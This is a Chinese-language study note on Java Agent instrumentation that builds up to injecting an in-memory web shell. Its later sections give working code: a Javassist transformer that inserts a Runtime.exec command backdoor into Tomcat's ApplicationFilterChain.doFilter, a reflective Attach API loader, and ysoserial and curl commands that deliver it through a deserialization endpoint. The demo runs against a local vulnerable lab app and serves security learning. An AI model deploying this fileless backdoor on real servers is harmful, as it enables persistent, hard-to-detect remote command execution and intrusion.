---
title: "Agent内存马基础"
slug: eu0siv788foo67ir
doc_id: 270778975
category: "运行时安全"
path: "运行时安全 / 内存马 / agent内存马"
created: 2026-05-21 09:59
updated: 2026-06-09 13:52
words: 21182
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/eu0siv788foo67ir
---
# Java Agent入门
## 简介
在学习之前我们需要了解一下Java Agent是什么东西。

在jdk1.5之后引入了<font style="color:rgb(82, 95, 127);">java.lang.instrument 包，该包提供了检测Java程序的api。比如用于监控、收集性能信息、诊断问题，通过java.lang.instrument 实现的工具我们称之为Java Agent。</font>

<font style="color:rgb(82, 95, 127);">Java Agent技术能够在不影响正常编译的情况下，在字节码层面对类和方法进行修改。</font>

<font style="color:rgb(82, 95, 127);">我们可以把Java Agent理解成一种代码注入的方式，Agent内存马就是利用了这一特性使其动态修改类的特定方法，将我们的恶意代码加进去。</font>

<font style="color:rgb(82, 95, 127);">Java Agent支持两种方式进行加载：</font>

+ <font style="color:rgb(82, 95, 127);">实现premain方法，在JVM启动前加载</font>
+ <font style="color:rgb(82, 95, 127);">实现agentmain方法，在JVM启动后加载</font>

## <font style="color:rgb(82, 95, 127);">实现premian方法</font>
premian函数声明如下，有**Instrumentation inst**参数的优先级更高

```plain
    public static void premain(String agentArgs, Instrumentation inst);
    public static void premain(String agentArgs);
```

接下来我们编写一个简单的Demo进行测试



首先创建一个maven项目，并创建一个实现premian方法的Demo类

```plain
package moon5.fun.premian;

import java.lang.instrument.Instrumentation;

public class PremainDemo {
    public static void premain(String agentArgs, Instrumentation inst) throws Exception {
        for (int i = 0; i < 10; i++) {
            System.out.println("hello I`m premain agent!!!");
        }
    }
}
```

<font style="color:rgb(102, 102, 102);">在</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">src/main/resources/</font>`<font style="color:rgb(102, 102, 102);">目录下创建</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">META-INF/MANIFEST.MF</font>`<font style="color:rgb(102, 102, 102);">，需要指定</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">Premain-Class</font>`<font style="color:rgb(102, 102, 102);">，确保最后一定要有空行</font>

```plain
Manifest-Version: 1.0
Premain-Class: moon5.fun.premian.PremainDemo

```

之后利用javac编译成class文件，再用jar命令打包成agent.jar（注意要在java目录中进行编译和打包）

```plain
jar cvfm agent.jar ..\resources\META-INF\MANIFEST.MF .\moon5\fun\premian\PremainDemo.class
```

再创建一个普通类作为测试demo

```plain
package moon5.fun.premian;

public class Hello {
    public static void main(String[] args) {
        System.out.println("hello world");
    }
}
```

创建Hello.mf(可以在本目录下，也可以在resources目录中)

```plain
Manifest-Version: 1.0
Main-Class: moon5.fun.premian.Hello

```

利用同样的方法打包成hello.jar

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779454038754-4d02ab67-73a2-4dd6-8500-6fe013affd0b.png)

接下来通过-javaagent:agent.jar参数在JVM启动前优先加载agent

```plain
java -javaagent:agent.jar -jar .\hello.jar
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779454070570-8472cb90-29c9-482d-9d27-80e18e8c8da2.png)

可以看到agent中premain的代码被优先执行了

## 实现agentmain方法
premain方法是在JVM启动前加载的，但大多数情况JVM都是已经运行了的，<font style="color:rgb(82, 95, 127);">在 jdk 1.6 中实现了attach-on-demand（按需附着），我们可以使用 Attach API 动态加载 agent ，然而 Attach API 在 tool.jar 中，jvm 启动时是默认不加载该依赖的，需要我们在 classpath 中额外进行指定</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779455669588-77cf9cb7-9b86-46c2-b551-a19809ca1b26.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779454617407-22b4b1dd-2b82-49ef-815e-9fdb6bcee409.png)

我们使用agentmain方法来进行代理操作

```plain
public static void agentmain (String agentArgs, Instrumentation inst)
public static void agentmain (String agentArgs)
```

先编写实现agentmain方法的Demo类，和之前一样

```plain
package moon5.fun.agentmain;

import java.lang.instrument.Instrumentation;

public class AgentmainDemo {
    public static void agentmain(String agentArgs, Instrumentation inst) throws Exception {
        for (int i = 0; i < 10; i++) {
            System.out.println("hello I`m premain agent!!!");
        }
    }
}

```

创建`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">Agent.mf</font>`<font style="color:rgb(102, 102, 102);">，加入</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">Agent-Class</font>`

```plain
Manifest-Version: 1.0
Main-Class: moon5.fun.agentmain.AgentMain
Agent-Class: moon5.fun.agentmain.AgentmainDemo

```

和之前不同的是，这种方法不是通过java命令的参数来指定的，<font style="color:rgb(102, 102, 102);">官方为了实现启动后加载，提供了</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">Attach API</font>`<font style="color:rgb(102, 102, 102);">。Attach API 很简单，只有 2 个主要的类，都在 </font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">com.sun.tools.attach</font>`<font style="color:rgb(102, 102, 102);"> 包里面。着重关注的是</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">VitualMachine</font>`<font style="color:rgb(102, 102, 102);">这个类。</font>

### <font style="color:rgb(102, 102, 102);">VitualMachine</font>
<font style="color:rgb(82, 95, 127);">VirtualMachine 可以来实现获取系统信息，内存dump、现成dump、类信息统计（例如JVM加载的类）。里面配备有几个方法LoadAgent，Attach 和 Detach 。下面来看看这几个方法的作用</font>

**<font style="color:rgb(82, 95, 127);">Attach</font>**<font style="color:rgb(82, 95, 127);"> </font><font style="color:rgb(82, 95, 127);">：该类允许我们通过给attach方法传入一个jvm的pid(进程id)，远程连接到jvm上</font>

```java
VirtualMachine vm = VirtualMachine.attach(v.id());
```

**<font style="color:rgb(82, 95, 127);">loadAgent</font>**<font style="color:rgb(82, 95, 127);">：向jvm注册一个代理程序agent，在该agent的代理程序中会得到一个Instrumentation实例，该实例可以 在class加载前改变class的字节码，也可以在class加载后重新加载。在调用Instrumentation实例的方法时，这些方法会使用ClassFileTransformer接口中提供的方法进行处理。</font>

**<font style="color:rgb(82, 95, 127);">Detach</font>**<font style="color:rgb(82, 95, 127);">：从 JVM 上面解除一个代理(agent)</font>

**<font style="color:rgb(82, 95, 127);">看一个官方的例子就能大概理解了</font>**

```plain
// com.sun.tools.attach.VirtualMachine

// 下面的示例演示如何使用VirtualMachine:

        // attach to target VM
        VirtualMachine vm = VirtualMachine.attach("2177");  
        // start management agent
        Properties props = new Properties();
        props.put("com.sun.management.jmxremote.port", "5000");
        vm.startManagementAgent(props);
        // detach
        vm.detach();

// 在此示例中，我们附加到由进程标识符2177标识的Java虚拟机。然后，使用提供的参数在目标进程中启动JMX管理代理。最后，客户端从目标VM分离。
```

### attacher
根据提供的api，我们可以编写一个attacher

<font style="color:rgb(82, 95, 127);">通过 VirtualMachine 类的 attach(pid) 方法，可以 attach 到一个运行中的 java 进程上，之后便可以通过 loadAgent(agentJarPath) 来将agent 的 jar 包注入到对应的进程，然后对应的进程会调用agentmain方法。</font>

```plain
package moon5.fun.agentmain;

import com.sun.tools.attach.VirtualMachine;

public class AgentMain {
    public static void main(String[] args) throws Exception {
        String id = args[0];
        String jarName = args[1];

        System.out.println("id ==> " + id);
        System.out.println("jarName ==> " + jarName);

        VirtualMachine virtualMachine = VirtualMachine.attach(id);
        virtualMachine.loadAgent(jarName);
        virtualMachine.detach();

        System.out.println("ends");
    }
}

```

接下来我们进行测试，准备好agent.jar和agentMain.jar

注意JVM在启动时默认不会加载tools.jar，我们可以手动指定classPath来解决

```plain
javac -cp ".;D:\develop\java\jdk866\lib\tools.jar" moon5\fun\agentmain\AgentMain.java
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779456481657-fa947843-3026-497e-bda6-8fbb341fe555.png)

运行一个测试类，让程序睡一会，确保目标JVM保持在运行

```plain
package moon5.fun.premian;

public class Hello {
    public static void main(String[] args) throws InterruptedException {
        System.out.println("hello world");
        Thread.sleep(600000);
    }
}

```

通过JPS获取目标PID

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779457241714-6d2bef99-65bb-427d-bcf0-67b73e70c01f.png)

执行attach，依旧要指定tools.jar的位置

```plain
java -cp ".;agentMain.jar;D:\develop\java\jdk866\lib\tools.jar" moon5.fun.agentmain.AgentMain  54728 F:\JavaLearing\agent\src\main\java\agent.jar
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779457471791-8b8bb6d6-7d78-4f2f-bb22-28954a9b64f9.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779457483141-35b8c788-1b5d-4341-95b8-eabdf39021ca.png)

成功attach并加载了agent



## 动态修改字节码
我们在实现premain和agentmain的时候，不仅能获取到agentArgs参数，还可以获取到Instrumentation实例，那么这个Instrumentation实例是什么呢？

`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">Instrumentation</font>`<font style="color:rgb(102, 102, 102);">是</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">JVMTIAgent</font>`<font style="color:rgb(102, 102, 102);">（JVM Tool Interface Agent）的一部分。Java agent通过这个类和目标JVM进行交互，从而达到修改数据的效果。</font>

<font style="color:rgb(82, 95, 127);">在 Instrumentation 中增加了名叫 transformer 的 Class 文件转换器，转换器可以改变二进制流的数据</font>

<font style="color:rgb(82, 95, 127);">Transformer 可以对未加载的类进行拦截，同时可对已加载的类进行重新拦截，所以根据这个特性我们能够实现动态修改字节码</font>

```plain
public interface Instrumentation {

    // 增加一个 Class 文件的转换器，转换器用于改变 Class 二进制流的数据，参数 canRetransform 设置是否允许重新转换。在类加载之前，重新定义 Class 文件，ClassDefinition 表示对一个类新的定义，如果在类加载之后，需要使用 retransformClasses 方法重新定义。addTransformer方法配置之后，后续的类加载都会被Transformer拦截。对于已经加载过的类，可以执行retransformClasses来重新触发这个Transformer的拦截。类加载的字节码被修改后，除非再次被retransform，否则不会恢复。
    void addTransformer(ClassFileTransformer transformer);

    // 删除一个类转换器
    boolean removeTransformer(ClassFileTransformer transformer);

    // 在类加载之后，重新定义 Class。这个很重要，该方法是1.6 之后加入的，事实上，该方法是 update 了一个类。
    void retransformClasses(Class<?>... classes) throws UnmodifiableClassException;

    // 判断目标类是否能够修改。
    boolean isModifiableClass(Class<?> theClass);

    // 获取目标已经加载的类。
    @SuppressWarnings("rawtypes")
    Class[] getAllLoadedClasses();

    ......
}
```

下面我们来介绍一下这其中的几个方法

### addTransformer
<font style="color:rgb(82, 95, 127);">addTransformer 方法来用于注册 Transformer，所以我们可以通过编写 ClassFileTransformer 接口的实现类来注册我们自己的转换器</font>

```plain
void addTransformer(ClassFileTransformer transformer)
```

<font style="color:rgb(82, 95, 127);">这样当类加载的时候，会进入我们自己的 Transformer 中的 transform 函数进行拦截</font>

<font style="color:rgb(82, 95, 127);"></font>

### <font style="color:rgb(82, 95, 127);">ClassFileTransformer</font>
<font style="color:rgb(102, 102, 102);">这是一个接口，它提供了一个</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">transform</font>`<font style="color:rgb(102, 102, 102);">方法：</font>

```plain
public interface ClassFileTransformer {
    default byte[]
    transform(  ClassLoader         loader,
                String              className,
                Class<?>            classBeingRedefined,
                ProtectionDomain    protectionDomain,
                byte[]              classfileBuffer) {
        ....
    }
}
```

<font style="color:rgb(102, 102, 102);">这个接口的功能在注释中写道（经过翻译）：</font>

```plain
// 代理使用addTransformer方法注册此接口的实现，以便在加载，重新定义或重新转换类时调用转换器的transform方法。该实现应覆盖此处定义的转换方法之一。在Java虚拟机定义类之前，将调用变压器。
// 有两种转换器，由Instrumentation.addTransformer（ClassFileTransformer，boolean）的canRetransform参数确定：
// 与canRetransform一起添加的具有重转换能力的转换器为true
// 与canRetransform一起添加为false或在Instrumentation.addTransformer（ClassFileTransformer）处添加的无法重新转换的转换器
// 在addTransformer中注册了转换器后，将为每个新的类定义和每个类重新定义调用该转换器。具有重转换功能的转换器也将在每个类的重转换上被调用。使用ClassLoader.defineClass或其本机等效项来请求新的类定义。使用Instrumentation.redefineClasses或其本机等效项进行类重新定义的请求。使用Instrumentation.retransformClasses或其本机等效项进行类重新转换的请求。在验证或应用类文件字节之前，将在处理请求期间调用转换器。如果有多个转换器，则通过链接转换调用来构成转换。也就是说，一次转换所返回的字节数组成为转换的输入（通过classfileBuffer参数）。
```

<font style="color:rgb(102, 102, 102);">简单概括一下：</font>

1. <font style="color:rgb(102, 102, 102);">使用</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">Instrumentation.addTransformer()</font>`<font style="color:rgb(102, 102, 102);">来加载一个转换器。</font>
2. <font style="color:rgb(102, 102, 102);">转换器的返回结果（</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">transform()</font>`<font style="color:rgb(102, 102, 102);">方法的返回值）将成为转换后的字节码。</font>
3. <font style="color:rgb(102, 102, 102);">对于没有加载的类，会使用</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">ClassLoader.defineClass()</font>`<font style="color:rgb(102, 102, 102);">定义它；对于已经加载的类，会使用</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">ClassLoader.redefineClasses()</font>`<font style="color:rgb(102, 102, 102);">重新定义，并配合</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">Instrumentation.retransformClasses</font>`<font style="color:rgb(102, 102, 102);">进行转换。</font>

### getAllLoadedClasses/isModfiableClasses
<font style="color:rgb(82, 95, 127);">getAllLoadedClasses 方法能列出所有已加载的 Class，我们可以通过遍历 Class 数组来寻找我们需要重定义的 class</font>

<font style="color:rgb(82, 95, 127);">isModifableClasses可以判断某个类是否能被加载</font>

```plain
package moon5.fun.agentmain;

import java.lang.instrument.Instrumentation;

public class AgentmainDemo {
    public static void agentmain(String agentArgs, Instrumentation inst) throws Exception {
        Class[] classes = inst.getAllLoadedClasses();
        for (Class aClass : classes) {
            System.out.println("class ==> " + aClass.getName() + "\n\t" + "Modifiable ==> " + (inst.isModifiableClass(aClass) ? "true" : "false") + "\n");
        }
    }
}

```

重新attach到某个JVM

```plain
hello world
class ==> moon5.fun.agentmain.AgentmainDemo
	Modifiable ==> true

class ==> moon5.fun.premian.Hello
	Modifiable ==> true

class ==> com.intellij.rt.execution.application.AppMainV2$1
	Modifiable ==> true

class ==> com.intellij.rt.execution.application.AppMainV2
	Modifiable ==> true
........
```

### retransformClasses
<font style="color:rgb(82, 95, 127);">retransformClasses 方法能对已加载的 class 进行重新定义，也就是说如果我们的目标类已经被加载的话，我们可以调用该函数，来重新触发这个Transformer的拦截，以此达到对已加载的类进行字节码修改的效果</font>

<font style="color:rgb(82, 95, 127);"></font>

### <font style="color:rgb(82, 95, 127);">Demo</font>
<font style="color:rgb(82, 95, 127);">首先利用 addTransformer 注册一个 transformer ，然后创建一个 ClassFileTransformer 抽象类的实现类，然后 override transform 方法</font>

**<font style="color:rgb(82, 95, 127);">DemoTest</font>**

```plain
package moon5.fun.instrumentation;

import java.lang.instrument.Instrumentation;

public class DemoTest {
    public static void agentmain(String agentArgs, Instrumentation inst) {
        try {
            System.out.println("agentArgs ==> " + agentArgs);
            System.out.println("isRetransformClassesSupported ==> " + inst.isRetransformClassesSupported());

            DefineTransformer transformer = new DefineTransformer();
            inst.addTransformer(transformer, true);
            System.out.println("agentmain loaded");

            boolean found = false;
            for (Class<?> clazz : inst.getAllLoadedClasses()) {
                if ("moon5.fun.premian.Hello".equals(clazz.getName())) {
                    found = true;
                    System.out.println("target ==> " + clazz.getName());
                    System.out.println("modifiable ==> " + inst.isModifiableClass(clazz));

                    if (inst.isModifiableClass(clazz)) {
                        inst.retransformClasses(clazz);
                        System.out.println("retransform done");
                    }
                }
            }

            if (!found) {
                System.out.println("target class not found");
            }
        } catch (Throwable e) {
            e.printStackTrace();
        }
    }
}

```

<font style="color:rgb(82, 95, 127);">注意：如果要拦截已经加载过的类，addTransformer必须加true，否则只能拦截首次加载的类</font>

**DefineTransformer**

```plain
package moon5.fun.instrumentation;

import java.lang.instrument.ClassFileTransformer;
import java.lang.instrument.IllegalClassFormatException;
import java.security.ProtectionDomain;

public class DefineTransformer implements ClassFileTransformer {
    @Override
    public byte[] transform(ClassLoader loader, String className, Class<?> classBeingRedefined, ProtectionDomain protectionDomain, byte[] classfileBuffer) throws IllegalClassFormatException {
        System.out.println(className);
        return new byte[0];
    }
}

```

注意：如果不修改字节码的话，必须返回null，不能返回空字节数组

注意：如果是修改已经被JVM加载过的字节码的话，需要在MF中设置<font style="color:rgb(82, 95, 127);">Can-Retransform-Classes: true 或 Can-Redefine-Classes: true</font>

```plain
Can-Retransform-Classes 是否支持类的重新替换
Can-Redefine-Classes 是否支持类的重新定义
```

```plain
Manifest-Version: 1.0
Main-Class: moon5.fun.agentmain.AgentMain
Agent-Class: moon5.fun.instrumentation.DemoTest
Can-Retransform-Classes: true

```

重新attach，成功拦截

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779504806827-46a58607-a779-49ea-a5a9-63f322f7e36e.png)



## Agent内存马注入
我们知道一般情况下目标JVM都是已经启动了的，所以在大多数情况中我们用到的都是agentmain

要实现内存马注入，第一件事就是找到一个类中的某个方法，这个方法必须满足下面两个条件：

+ 该方法一定会被执行
+ 不会影响正常的业务逻辑

### 利用条件
  - 能对目标 JVM 做 Attach

  - 进程权限足够，通常同用户或管理员

  - 目标 JVM 支持 Instrumentation

  - Agent JAR 的 MANIFEST 正确，含 Agent-Class 和 agentmain

  - 目标环境没做 attach 限制或加固

  - JDK/依赖版本兼容

  - 能够上传jar包

  - 具有RCE或者反序列化入口

### springboot
我们都学过Filter内存马，肯定都知道在我们的请求到达servlet之前，会经过Filter，以此来对我们的请求进行过滤

<font style="color:rgb(82, 95, 127);">doFilter 函数作用是依次调用 Filter 链上的 Filter，所以 doFilter 函数是一定会被调用的</font>

<font style="color:rgb(82, 95, 127);">同时在 ApplicationFilterChain#doFilter 中还封装了我们用户请求的 request 和 response ，那么如果我们能够注入该方法，那么我们不就可以直接获取用户的请求，将执行结果写在 response 中进行返回</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779505530889-67db11e7-1b0a-4b36-b9c1-0ac73e74c6b5.png)

新建一个带有反序列化漏洞的sprintboot项目，编写Demo

```plain
package moon5.fun.controller;

import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
import org.springframework.web.bind.annotation.*;

import java.io.InputStream;
import java.io.ObjectInputStream;

@RestController
public class Web {

    @ResponseBody
    @RequestMapping("/cc11")
    public String cc11(HttpServletRequest request, HttpServletResponse response) throws Exception {
        InputStream is = request.getInputStream();
        ObjectInputStream ois = new ObjectInputStream(is);
        ois.readObject();
        return "OK!!!";
    }
    
    @ResponseBody
    @RequestMapping("/")
    public String demo(HttpServletRequest request, HttpServletResponse response) {
        return "This is Demo";
    }
}

```

添加cc和javassist依赖

```plain
      <dependency>
            <groupId>commons-collections</groupId>
            <artifactId>commons-collections</artifactId>
            <version>3.2.1</version>
        </dependency>
        <dependency>
            <groupId>org.javassist</groupId>
            <artifactId>javassist</artifactId>
            <version>3.30.2-GA</version>
        </dependency>
```



#### 反序列化注入
<font style="color:rgb(82, 95, 127);">主要步骤如下：</font>

1. <font style="color:rgb(82, 95, 127);">编写 agent.jar 从而实现 org.apache.catalina.core.ApplicationFilterChain#doFilter 进行字节码修改</font>
2. <font style="color:rgb(82, 95, 127);">利用 cc11 的反序列化漏洞将我们的加载代码打进去，然后使其执行来加载我们的 agent.jar</font>

<font style="color:rgb(82, 95, 127);"></font>

<font style="color:rgb(82, 95, 127);">首先注册我们的 DefineTransformer ，然后遍历已加载的 class，如果存在的话那么就调用 retransformClasses 对其进行重定义</font>

**<font style="color:rgb(82, 95, 127);">AgentMain</font>**

```plain
package moon5.fun.filterAgent;

import moon5.fun.instrumentation.DefineTransformer;

import java.lang.instrument.Instrumentation;

public class AgentMain {
    public static final String className = "org.apache.catalina.core.ApplicationFilterChain";

    public static void agentMain(String agentArgs, Instrumentation inst) {
        inst.addTransformer(new DefineTransformer(), true);
        for (Class clazz : inst.getAllLoadedClasses()) {
            if (className.equals(clazz.getName())) {
                if (inst.isModifiableClass(clazz)) {
                    try {
                        inst.retransformClasses(clazz);
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
            }
        }
    }
}

```

**DefineTransformer**

<font style="color:rgb(82, 95, 127);">对 transform 拦截的类进行 if 判断，如果被拦截的 classname 等于 ApplicationFilterChain 的话那么就对其进行字节码动态修改</font>

<font style="color:rgb(82, 95, 127);">这里利用 insertBefore ，将其插入到前面，从而减少对原程序的功能破坏</font>

```plain
package moon5.fun.filterAgent;

import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtMethod;

import java.security.ProtectionDomain;

public class DefineTransformer {

    public static final String ClassName = "org.apache.catalina.core.ApplicationFilterChain";

    public byte[] transform(ClassLoader loader, String className, Class<?> classBeingRedefined, ProtectionDomain protectionDomain, byte[] classfileBuffer) {
        className = className.replace("/",".");
        if (className.equals(ClassName)){
            System.out.println("Find the Inject Class: " + ClassName);
            ClassPool pool = ClassPool.getDefault();
            try {
                CtClass c = pool.getCtClass(className);
                CtMethod m = c.getDeclaredMethod("doFilter");
                m.insertBefore("javax.servlet.http.HttpServletRequest req =  request;\n" +
                        "javax.servlet.http.HttpServletResponse res = response;\n" +
                        "java.lang.String cmd = request.getParameter(\"cmd\");\n" +
                        "if (cmd != null){\n" +
                        "    try {\n" +
                        "        java.io.InputStream in = Runtime.getRuntime().exec(cmd).getInputStream();\n" +
                        "        java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(in));\n" +
                        "        String line;\n" +
                        "        StringBuilder sb = new StringBuilder(\"\");\n" +
                        "        while ((line=reader.readLine()) != null){\n" +
                        "            sb.append(line).append(\"\\n\");\n" +
                        "        }\n" +
                        "        response.getOutputStream().print(sb.toString());\n" +
                        "        response.getOutputStream().flush();\n" +
                        "        response.getOutputStream().close();\n" +
                        "    } catch (Exception e){\n" +
                        "        e.printStackTrace();\n" +
                        "    }\n" +
                        "}");
                byte[] bytes = c.toBytecode();
                // 将 c 从 classpool 中删除以释放内存
                c.detach();
                return bytes;
            } catch (Exception e){
                e.printStackTrace();
            }
        }
        return new byte[0];
    }
}

```

通过mvn进行打包

```plain
    <build>
        <plugins>
            <plugin>
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-jar-plugin</artifactId>
                <version>3.4.2</version>
                <configuration>
                    <includes>
                        <include>moon5/fun/filterAgent/AgentMain.class</include>
                        <include>moon5/fun/filterAgent/DefineTransformer.class</include>
                    </includes>
                    <archive>
                        <manifestEntries>
                            <Agent-Class>moon5.fun.filterAgent.AgentMain</Agent-Class>
                            <Can-Retransform-Classes>true</Can-Retransform-Classes>
                            <Can-Redefine-Classes>true</Can-Redefine-Classes>
                        </manifestEntries>
                    </archive>
                </configuration>
            </plugin>
        </plugins>
    </build>
```

```plain
mvn clean package
```

至此我们的agent.jar就编写完成了

之后我们通过反序列化将agent.jar加载进去，大致思路为获取到jvm的pid号后，调用loadAgent方法将agent.jar注入进去

```plain
try{
    java.lang.String path = "/Users/xxxxx/Desktop/java/AgentMain/target/AgentMain-1.0-SNAPSHOT-jar-with-dependencies.jar";
    java.io.File toolsPath = new java.io.File(System.getProperty("java.home").replace("jre","lib") + java.io.File.separator + "tools.jar");
    java.net.URL url = toolsPath.toURI().toURL();
    java.net.URLClassLoader classLoader = new java.net.URLClassLoader(new java.net.URL[]{url});
    Class/*<?>*/ MyVirtualMachine = classLoader.loadClass("com.sun.tools.attach.VirtualMachine");
    Class/*<?>*/ MyVirtualMachineDescriptor = classLoader.loadClass("com.sun.tools.attach.VirtualMachineDescriptor");
    java.lang.reflect.Method listMethod = MyVirtualMachine.getDeclaredMethod("list",null);
    java.util.List/*<Object>*/ list = (java.util.List/*<Object>*/) listMethod.invoke(MyVirtualMachine,null);

    System.out.println("Running JVM list ...");
    for(int i=0;i<list.size();i++){
        Object o = list.get(i);
        java.lang.reflect.Method displayName = MyVirtualMachineDescriptor.getDeclaredMethod("displayName",null);
        java.lang.String name = (java.lang.String) displayName.invoke(o,null);
        // 列出当前有哪些 JVM 进程在运行 
        // 这里的 if 条件根据实际情况进行更改
        if (name.contains("com.vuln.demo.DemoApplication")){
            // 获取对应进程的 pid 号
            java.lang.reflect.Method getId = MyVirtualMachineDescriptor.getDeclaredMethod("id",null);
            java.lang.String id = (java.lang.String) getId.invoke(o,null);
            System.out.println("id >>> " + id);
            java.lang.reflect.Method attach = MyVirtualMachine.getDeclaredMethod("attach",new Class[]{java.lang.String.class});
            java.lang.Object vm = attach.invoke(o,new Object[]{id});
            java.lang.reflect.Method loadAgent = MyVirtualMachine.getDeclaredMethod("loadAgent",new Class[]{java.lang.String.class});
            loadAgent.invoke(vm,new Object[]{path});
            java.lang.reflect.Method detach = MyVirtualMachine.getDeclaredMethod("detach",null);
            detach.invoke(vm,null);
            System.out.println("Agent.jar Inject Success !!");
            break;
        }
    }
} catch (Exception e){
    e.printStackTrace();
}
```

java文件中只需要上面的代码片段，因为需要将其注入到doFilter中

这里我们使用二次开发的yso来快速生成payload

[https://github.com/KpLi0rn/ysoserial](https://github.com/KpLi0rn/ysoserial)

```plain
java -jar .\ysoserial-0.0.6-SNAPSHOT-all.jar CommonsCollections11 codefile:F:\JavaLearing\agent\src\main\java\moon5\fun\filterAgent\Test.java > .\out\agent.ser
```

利用curl直接打进去

```plain
curl -v "http://127.0.0.1:10008/cc11" --data-binary "@./out/agent.ser"
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779522011901-b397c614-b2db-4f69-ab5b-135ea7a78ded.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779522031179-43861879-3dd5-484f-8f62-9e7180aa9032.png)成功注入进去了

测试是否可以命令执行

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1779522158763-2d8a2c01-e8a9-484e-92c1-b63376f75002.png)
